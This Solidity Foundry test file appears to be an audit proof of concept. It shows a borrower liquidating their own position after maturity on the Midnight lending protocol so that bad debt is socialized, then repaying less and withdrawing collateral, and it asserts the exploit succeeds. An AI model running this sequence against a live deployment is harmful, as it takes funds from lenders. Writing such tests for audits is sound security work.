// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {IMidnight, Market, Offer, CollateralParams} from "../src/interfaces/IMidnight.sol";

contract BadDebtPostMaturityBugPOC is BaseTest {
    function test_BadDebtPostMaturityBug() public {
        // Setup a market with 1 collateral
        CollateralParams[] memory collaterals = new CollateralParams[](1);
        uint256 expectedMaxLif = _maxLif(LLTV_4, LIQUIDATION_CURSOR_LOW);
        collaterals[0] = CollateralParams({
            token: address(collateralToken1),
            oracle: address(oracle1),
            lltv: LLTV_4, // valid LLTV
            maxLif: expectedMaxLif
        });
        
        Market memory market = Market({
            loanToken: address(loanToken),
            collateralParams: collaterals,
            maturity: block.timestamp + 30 days,
            enterGate: address(0),
            liquidatorGate: address(0),
            rcfThreshold: 1e6
        });
        
        bytes32 marketId = midnight.toId(market);

        // Lender supplies 1000 WAD
        deal(address(loanToken), lender, 1000e18);
        
        // Setup offer from lender
        Offer memory offer = Offer({
            maker: lender,
            market: market,
            tick: 0,
            group: bytes32(0),
            start: uint32(block.timestamp),
            expiry: uint32(block.timestamp + 100 days),
            maxAssets: 0,
            maxUnits: 200e18,
            buy: true,
            reduceOnly: false,
            receiverIfMakerIsSeller: lender,
            ratifier: address(dummyRatifier),
            callback: address(0),
            callbackData: ""
        });

        // Borrower supplies 100 WAD collateral
        deal(address(collateralToken1), borrower, 100e18);
        vm.startPrank(borrower);
        collateralToken1.approve(address(midnight), 100e18);
        midnight.supplyCollateral(market, 0, 100e18, borrower);

        // Oracle price initially high so borrower can borrow
        oracle1.setPrice(2e36); // 1 collateral = 2 loan tokens

        // Borrower borrows 120 WAD
        midnight.take(
            offer,
            "",
            120e18,
            borrower,
            borrower,
            address(0),
            ""
        );
        vm.stopPrank();

        // Oracle price crashes: 1 collateral = 1 loan token
        oracle1.setPrice(1e36);

        // Fast forward to exactly 1 second after maturity
        vm.warp(market.maturity + 1);

        // Calculate expected remaining debt after bad debt socialization
        // badDebt = 120e18 - max_value
        // remaining debt = 120e18 - badDebt = max_value
        uint256 expectedNewDebt = uint256(100e18 * 1e18) / expectedMaxLif;

        deal(address(loanToken), borrower, expectedNewDebt + 1e18); // Give borrower enough to repay

        vm.startPrank(borrower);
        loanToken.approve(address(midnight), type(uint256).max);
        
        // Borrower calls liquidate on themselves
        // Passing seizedAssets = 0, repaidUnits = expectedNewDebt
        midnight.liquidate(
            market,
            0,
            0,
            expectedNewDebt,
            borrower,
            true, // postMaturityMode
            borrower, // receiver
            address(0),
            ""
        );
        
        uint256 remainingDebt = midnight.debtOf(marketId, borrower);
        if (remainingDebt > 0) {
            midnight.repay(market, remainingDebt, borrower, address(0), "");
        }
        uint256 remainingCollateral = midnight.collateral(marketId, borrower, 0);

        // Borrower withdraws remaining collateral
        if (remainingCollateral > 0) {
            midnight.withdrawCollateral(market, 0, remainingCollateral, borrower, borrower);
        }
        vm.stopPrank();

        uint256 borrowerFinalCollateral = collateralToken1.balanceOf(borrower);
        // Assert the exploit succeeded
        require(midnight.debtOf(marketId, borrower) == 0, "Debt should be 0");
        require(borrowerFinalCollateral > 0, "Borrower should have extracted collateral");
    }
}